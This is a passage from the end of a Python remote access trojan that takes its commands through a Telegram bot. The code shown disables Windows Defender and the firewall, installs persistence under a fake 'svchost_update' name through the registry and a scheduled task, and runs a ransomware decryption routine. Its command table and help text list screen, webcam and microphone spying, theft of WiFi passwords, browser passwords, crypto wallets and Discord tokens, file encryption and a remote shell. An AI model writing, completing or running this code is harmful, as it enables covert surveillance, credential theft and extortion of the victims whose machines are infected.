         % (cnt, key.hex(), key.hex()))


def cmd_decrypt(cid, args):
    k = args.strip()
    if not k:
        send(cid, "Usage: /decrypt KEY")
        return
    try:
        key = bytes.fromhex(k)
    except Exception:
        send(cid, "Invalid key.")
        return
    cnt = 0
    root = cwd_get() or os.path.expanduser("~")
    for dirpath, _, filenames in os.walk(os.path.expanduser("~")):
        for fn in filenames:
            if not fn.endswith(".locked"):
                continue
            try:
                _dec_one(os.path.join(dirpath, fn), key)
                cnt += 1
            except Exception:
                pass
    send(cid, "✅ %d files restored." % cnt)


def cmd_killdef(cid, args):
    send(cid, "🛡 Disabling Defender/Firewall...")
    cmds = [
        "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue",
        "Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue",
        "Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue",
        "Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue",
        "Add-MpPreference -ExclusionPath 'C:\\' -ErrorAction SilentlyContinue",
        "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False -ErrorAction SilentlyContinue",
    ]
    for c in cmds:
        ps(c)
    run("netsh advfirewall set allprofiles state off")
    run("sc stop WinDefend")
    run("sc config WinDefend start= disabled")
    run("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 1 /f")
    out = ps("(Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled,AntivirusEnabled | Format-List | Out-String)")
    send(cid, "🛡 Done.\n" + out[:1500])


# --------------------------------------------------------------------------
# 8) PERSISTENCE
# --------------------------------------------------------------------------

def cmd_persist(cid, args):
    if not IS_WIN:
        send(cid, "Windows only.")
        return
    target = os.path.join(os.environ.get("APPDATA", BASE_DIR), "svchost_update.pyw")
    try:
        shutil.copy2(os.path.abspath(__file__), target)
    except Exception as e:
        send(cid, "Could not copy: %s" % e)
        return
    pyw = sys.executable.replace("python.exe", "pythonw.exe")
    run('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v SysUpdate /t REG_SZ /d "\\"%s\\" \\"%s\\"" /f'
        % (pyw, target))
    run('schtasks /create /tn "SysUpdate" /tr "\\"%s\\" \\"%s\\"" /sc onlogon /rl highest /f'
        % (pyw, target))
    send(cid, "♻️ Persistence installed:\n%s\nRegistry Run + Scheduled Task" % target)


# --------------------------------------------------------------------------
# COMMAND TABLE
# --------------------------------------------------------------------------

COMMANDS = {
    "screen": cmd_screen, "ss": cmd_screen,
    "webcam": cmd_webcam, "cam": cmd_webcam,
    "record": cmd_record,
    "listen": cmd_listen, "stoplisten": cmd_stoplisten,
    "sysinfo": cmd_sysinfo, "info": cmd_sysinfo,
    "ip": cmd_ip,
    "location": cmd_location, "loc": cmd_location,
    "whoami": cmd_whoami,
    "admin": cmd_admin,
    "ls": cmd_ls, "dir": cmd_ls,
    "pwd": cmd_pwd,
    "cd": cmd_cd,
    "read": cmd_read, "cat": cmd_read,
    "write": cmd_write,
    "mkdir": cmd_mkdir,
    "del": cmd_del, "rm": cmd_del,
    "download": cmd_download, "get": cmd_download,
    "wifi": cmd_wifi,
    "cmd": cmd_cmd, "sh": cmd_cmd,
    "lock": cmd_lock,
    "blockinput": cmd_blockinput,
    "msg": cmd_msg,
    "speak": cmd_speak,
    "url": cmd_url, "open": cmd_url,
    "tasklist": cmd_tasklist, "ps": cmd_tasklist,
    "taskkill": cmd_taskkill, "kill": cmd_taskkill,
    "reboot": cmd_reboot,
    "shutdown": cmd_shutdown,
    "ngrok": cmd_ngrok,
    "wallet": cmd_wallet,
    "chromepass": cmd_chromepass, "passwords": cmd_chromepass,
    "discord_inject": cmd_discord, "discord": cmd_discord,
    "encrypt": cmd_encrypt,
    "decrypt": cmd_decrypt,
    "killdef": cmd_killdef,
    "persist": cmd_persist,
}

HELP = """🤖 Telegram Remote Control

📡 System
/screen — screenshot
/webcam — camera
/listen · /stoplisten — live microphone
/record [sec] — audio recording
/sysinfo — hardware info
/ip — public IP
/location — location (map link)
/whoami — current user
/admin — is administrator?

📁 Files
/ls — directory listing
/pwd · /cd [path] — directory
/read [file] — read
/write [file] [text] — write
/mkdir [folder] — create
/del [file] — delete
/download [path] — download file/folder
/wifi — WiFi passwords

⚙️ Control
/cmd [command] — terminal
/lock — lock screen
/blockinput — mouse/keyboard lock
/msg [text] — screen message
/speak [text] — text-to-speech
/url [link] — open link
/tasklist — processes
/taskkill [pid|name] — stop process
/reboot · /shutdown

🌐 /ngrok [token] — RDP tunnel
💰 /wallet — wallet files
🔑 /chromepass — browser passwords
💉 /discord_inject — Discord token
💀 /encrypt [folder] · /decrypt KEY
🛡 /killdef — Disable Defender/Firewall
♻️ /persist — auto-start
"""


# --------------------------------------------------------------------------
# OWNER / DISPATCH
# --------------------------------------------------------------------------

def load_owner():
    global OWNER_ID
    try:
        if os.path.exists(OWNER_FILE):
            with open(OWNER_FILE) as f:
                OWNER_ID = int(json.load(f).get("owner", 0))
    except Exception:
        pass
    return OWNER_ID


def save_owner(uid):
    global OWNER_ID
    OWNER_ID = uid
    try:
        with open(OWNER_FILE, "w") as f:
            json.dump({"owner": uid, "since": datetime.now().isoformat()}, f)
    except Exception:
        pass


def handle(msg):
    chat = msg.get("chat", {})
    cid = chat.get("id")
    uid = msg.get("from", {}).get("id")
    text = (msg.get("text") or "").strip()
    if not cid or not text:
        return

    if not text.startswith("/"):
        return

    parts = text[1:].split(" ", 1)
    cmd = parts[0].split("@")[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if cmd in ("start", "help"):
        if OWNER_ID == 0:
            save_owner(uid)
            send(cid, "✅ Owner saved: %s\n\nOnly you can issue commands from this bot now.\n\n%s" % (uid, HELP))
        elif uid != OWNER_ID:
            send(cid, "⛔ This bot belongs to its owner.")
        else:
            send(cid, HELP)
        return

    if uid != OWNER_ID and cid != OWNER_ID:
        send(cid, "⛔ Unauthorized.")
        return

    fn = COMMANDS.get(cmd)
    if not fn:
        send(cid, "❓ Unknown command: /%s\n/help" % cmd)
        return
    try:
        fn(cid, args)
    except Exception:
        send(cid, "⚠️ Error:\n" + traceback.format_exc()[-1500:])


def main():
    global BOT_TOKEN, API
    if not BOT_TOKEN:
        print("[!] Token missing.")
        print("    python bot.py 8962205786:AAGap7FOWXR_NnDnV6wdoJ-_fBr712vM5tk")
        sys.exit(1)
    load_owner()
    me = api("getMe")
    if not me.get("ok"):
        print("[!] Invalid token:", me.get("description"))
        sys.exit(1)
    uname = me["result"].get("username")
    print("[+] @%s is running. Owner: %s" % (uname, OWNER_ID or "(waiting for first /start)"))
    if OWNER_ID:
        send(OWNER_ID, "🟢 Bot online.\nMachine: %s\nUser: %s\n\n/help"
             % (platform.node(), os.environ.get("USERNAME", "?")))
    offset = 0
    while True:
        try:
            r = requests.get(API + "/getUpdates",
                             params={"offset": offset, "timeout": 30},
                             timeout=45)
            data = r.json()
            if not data.get("ok"):
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                m = upd.get("message") or upd.get("edited_message")
                if m:
                    threading.Thread(target=handle, args=(m,), daemon=True).start()
        except KeyboardInterrupt:
            break
        except Exception:
            time.sleep(3)


if __name__ == "__main__":
    main()
